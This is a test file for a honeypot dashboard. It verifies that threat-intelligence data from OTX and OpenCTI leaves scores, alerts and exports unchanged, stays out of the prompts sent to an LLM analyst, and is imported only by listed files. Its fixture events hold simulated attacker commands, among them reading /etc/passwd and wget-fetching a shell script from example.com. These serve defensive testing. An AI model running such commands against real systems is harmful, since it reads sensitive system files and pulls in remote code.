import fs from "node:fs"
import path from "node:path"
import { afterEach, beforeEach, expect, it, vi } from "vitest"
import { entry, SERVER, TOKEN, withOpencti } from "./opencti-util"
import { json, KEY, pause, pub, pulses, until, withOtx, type WithOtx } from "./otx-util"
import { ev, http, iso, SHA } from "./thread-events"

// What OTX and OpenCTI say is for people to look at. Scores, verdicts, alerts and the analyst must be the
// same with it and without it.

vi.mock("next/server", async (original) => ({ ...(await original<typeof import("next/server")>()), connection: async () => {} }))
vi.setConfig({ testTimeout: 30_000, hookTimeout: 30_000 })

let on: WithOtx
beforeEach(() => {
  for (const m of ["log", "warn", "error"] as const) vi.spyOn(console, m).mockImplementation(() => {})
  // Two answers are compared, and a minute that begins in between is one more in a histogram. The timers go on.
  vi.useFakeTimers({ toFake: ["Date"] })
})
afterEach(async () => {
  await on?.close()
  vi.useRealTimers()
  vi.restoreAllMocks()
})

it("changes no answer but for the part of its own, and is in nothing that a model gets", async () => {
  const at = Date.now() - 20 * 60_000
  const events = [
    ev({ DateTime: iso(at), ID: "s-1", SourceIp: pub(1), User: "root", Password: "example", Status: "Start" }),
    ev({ DateTime: iso(at + 1000), ID: "s-1", SourceIp: pub(1), User: "root", Command: "uname -a; cat /etc/passwd" }),
    ev({ DateTime: iso(at + 2000), ID: "s-1", SourceIp: pub(1), Command: "wget http://example.com/a.sh" }),
    ev({ DateTime: iso(at + 3000), ID: "s-1", SourceIp: pub(1), Msg: "Artifact captured", Artifact: { SHA256: SHA, SHA1: "b".repeat(40), MD5: "c".repeat(32), Size: 12, MIME: "text/x-shellscript", Source: "http://example.com/a.sh", Filename: "a.sh" } }),
    http({ DateTime: iso(at + 4000), ID: "req-1", SourceIp: pub(2), RequestURI: "/login" }),
  ]
  on = await withOtx({ events, key: null })
  const MARK = "Name that only OTX has"
  on.otx.reply = json(pulses(1337, [MARK], { validation: [{ source: "whitelist" }, { source: "false_positive" }] }))
  const { body: inv } = await on.own.post<{ id: string }>("/api/notebook", { op: "addItem", title: "Case", item: { type: "session", value: "s-1", snapshot: { protocol: "SSH", ip: pub(1) } } })

  const gets = [
    "/api/events?range=all&withStats=1", "/api/stats?range=all", "/api/threads?range=all", "/api/threads?range=all&view=sessions", `/api/threads/attacker?range=all&ip=${pub(1)}`,
    `/api/threads/drivers?range=all&ip=${pub(1)}`, `/api/threads/automation?range=all&ip=${pub(1)}`, "/api/threads/techniques?range=all", `/api/insights/ip?ip=${pub(1)}`, "/api/insights/session?id=s-1",
    `/api/insights/context?ip=${pub(1)}`, `/api/notebook/export?investigation=${inv.id}&format=json`, "/api/exposure",
  ]
  const rule = { id: "r1", name: "Rule", enabled: true, severity: "warning", conditions: [], window: "1h", thresholdOp: "gte", threshold: 1, groupBy: "SourceIp", intervalSeconds: 60, cooldownMinutes: 10, channels: [] }
  const asked: string[] = []
  vi.stubGlobal("fetch", async (_: string, init: RequestInit) => {
    asked.push(String(init.body))
    return Response.json({ answer: "An answer.", provider: "p", model: "m" })
  })
  const all = async () => {
    const out: Record<string, unknown> = {}
    for (const url of gets) {
      const res = await on.own.call(url)
      const rest = (await res.json()) as { otx?: unknown; investigations?: { entries?: unknown; updatedAt?: unknown }[] }
      delete rest.otx
      // The answers to the questions below are saved there.
      for (const i of url.includes("/export") ? rest.investigations! : []) Object.assign(i, { entries: [], updatedAt: "" })
      out[url] = [res.status, JSON.parse(JSON.stringify(rest).replaceAll(/"(?:generatedAt|exportedAt|now|at)":(?:\d+|"[^"]*")/g, '"at":0'))]
    }
    out.rule = (await on.own.post("/api/alerts/test-rule", rule)).body
    asked.length = 0
    await on.own.post("/api/analyst/ask", { question: `Who is ${pub(1)}?`, sessionId: "s-1" })
    await on.own.post(`/api/notebook/investigations/${inv.id}/ask`, { question: "Who?", items: ["session:s-1"] })
    out.asked = [...asked]
    return out
  }
  const before = await all()
  expect(on.otx.seen).toEqual([])
  expect((before.asked as string[]).length).toBe(2)

  on.client.setKey(KEY)
  await on.own.get(gets[2])
  await until(() => on.otx.seen.length > 1, "both lookups")
  await pause(50)
  const shown = await on.own.get<{ otx: object }>(`/api/insights/ip?ip=${pub(1)}`)
  expect(JSON.stringify(shown.otx)).toContain(MARK)
  const after = await all()
  expect(after).toEqual(before)
  expect(JSON.stringify(after)).not.toMatch(/1337|Name that only/)
})

it("nor does what OpenCTI knows", async () => {
  const at = Date.now() - 20 * 60_000
  const events = [
    ev({ DateTime: iso(at), ID: "s-1", SourceIp: pub(1), User: "root", Command: "uname -a; cat /etc/passwd" }),
    ev({ DateTime: iso(at + 1000), ID: "s-1", SourceIp: pub(1), Msg: "Artifact captured", Artifact: { SHA256: SHA, MD5: "", Size: 12, MimeType: "text/plain", Source: "http_upload" } }),
  ]
  const cti = await withOpencti({ events, token: null })
  try {
    cti.cti.known = json(entry(1337, 1338, 99))
    const gets = [
      "/api/events?range=all&withStats=1", "/api/stats?range=all", "/api/threads?range=all", "/api/threads?range=all&view=sessions", `/api/threads/attacker?range=all&ip=${pub(1)}`, `/api/threads/drivers?range=all&ip=${pub(1)}`,
      `/api/threads/automation?range=all&ip=${pub(1)}`, `/api/insights/ip?ip=${pub(1)}`, "/api/insights/session?id=s-1", `/api/insights/context?sha256=${SHA}`, "/api/artifacts?range=all", "/api/exposure",
    ]
    const asked: string[] = []
    vi.stubGlobal("fetch", async (_: string, init: RequestInit) => {
      asked.push(String(init.body))
      return Response.json({ answer: "An answer.", provider: "p", model: "m" })
    })
    const all = async () => {
      const out: Record<string, unknown> = {}
      for (const url of gets) {
        const rest = await cti.own.get<{ opencti?: unknown }>(url)
        delete rest.opencti
        out[url] = JSON.parse(JSON.stringify(rest).replaceAll(/"(?:generatedAt|now|at)":(?:\d+|"[^"]*")/g, '"at":0'))
      }
      asked.length = 0
      await cti.own.post("/api/analyst/ask", { question: `Who is ${pub(1)}?`, sessionId: "s-1" })
      return { ...out, asked: [...asked] }
    }
    const before = await all()
    expect(before.asked).toHaveLength(1)
    cti.client.setServer(TOKEN, SERVER)
    expect(await cti.client.testServer()).toBe("ok")
    await cti.own.get("/api/artifacts?range=all")
    await cti.own.get("/api/threads?range=all")
    await until(() => new Set(cti.cti.values()).size === 2, "both lookups")
    await pause(50)
    expect(JSON.stringify(await cti.own.get("/api/artifacts?range=all"))).toContain("1337")
    expect(JSON.stringify(await cti.own.get("/api/threads?range=all"))).toContain("1337")
    expect(await all()).toEqual(before)
  } finally {
    await cti.close()
  }
})

it("what OpenCTI knows is used by the routes that show it, sharing, the purge and its card only", () => {
  const files = (fs.readdirSync("src", { recursive: true }) as string[]).filter((f) => /\.tsx?$/.test(f) && !f.startsWith("lib/server/opencti/"))
  const users = files.filter((f) => /from "[^"]*\/opencti\/[\w-]+"|import\("[^"]*\/opencti\//.test(fs.readFileSync(path.join("src", f), "utf8"))).sort()
  expect(users).toEqual([
    "app/api/artifacts/route.ts", "app/api/config/opencti/route.ts", "app/api/events/route.ts", "app/api/insights/context/route.ts", "app/api/insights/ip/route.ts", "app/api/insights/session/route.ts", "app/api/opencti/known/route.ts",
    "app/api/opencti/open/route.ts", "app/api/threads/attacker/route.ts", "app/api/threads/route.ts", "instrumentation.ts", "lib/server/purge-stores.ts",
    "lib/server/share/candidates.ts", "lib/server/share/gates.ts", "lib/server/share/opencti-ledger.ts", "lib/server/share/opencti.ts",
  ])
})

it("is used by the routes that show it, sharing, the purge and the key's card only", () => {
  const files = (fs.readdirSync("src", { recursive: true }) as string[]).filter((f) => /\.tsx?$/.test(f) && !f.startsWith("lib/server/otx/"))
  const users = files.filter((f) => /from "[^"]*\/otx\/[\w-]+"|import\("[^"]*\/otx\//.test(fs.readFileSync(path.join("src", f), "utf8"))).sort()
  expect(users).toEqual([
    "app/api/config/otx/route.ts", "app/api/events/route.ts", "app/api/insights/ip/route.ts", "app/api/insights/session/route.ts", "app/api/otx/counts/route.ts", "app/api/threads/attacker/route.ts", "app/api/threads/route.ts",
    "instrumentation.ts", // deletes temp files at start
    "lib/server/opencti/address.ts", // reads addresses with its helpers
    "lib/server/opencti/client.ts", // makes marks for the record of what was shared
    "lib/server/owner-check.ts", // as address.ts
    "lib/server/purge-stores.ts",
    "lib/server/share/candidates.ts", "lib/server/share/gates.ts", "lib/server/share/ledger.ts", "lib/server/share/opencti.ts", "lib/server/share/remove.ts", "lib/server/share/share.ts",
  ])
})
